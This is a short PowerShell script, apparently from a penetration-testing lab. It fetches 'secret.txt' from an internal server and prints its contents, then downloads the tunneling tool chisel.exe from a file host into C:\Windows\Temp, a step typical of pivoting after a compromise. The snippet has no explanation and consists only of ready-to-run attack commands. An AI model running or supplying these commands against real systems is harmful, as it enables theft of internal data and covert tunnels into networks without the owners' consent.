$ErrorActionPreference='Continue'
try { $r = Invoke-WebRequest -Uri 'http://10.10.0.4:8080/secret.txt' -UseBasicParsing -TimeoutSec 8 -ErrorAction Stop; Write-Output ("INTERNAL_OK=" + $r.Content) } catch { Write-Output ("INTERNAL_ERR=" + $_.Exception.Message) }
Remove-Item 'C:\Windows\Temp\chisel.exe' -Force -ErrorAction SilentlyContinue
try { Invoke-WebRequest -Uri 'http://files.lab.local/chisel.exe' -OutFile 'C:\Windows\Temp\chisel.exe' -UseBasicParsing -TimeoutSec 30 -ErrorAction Stop; Write-Output ("CHISEL_DOWNLOADED=" + (Test-Path 'C:\Windows\Temp\chisel.exe')) } catch { Write-Output ("CHISEL_DL_ERR=" + $_.Exception.Message) }
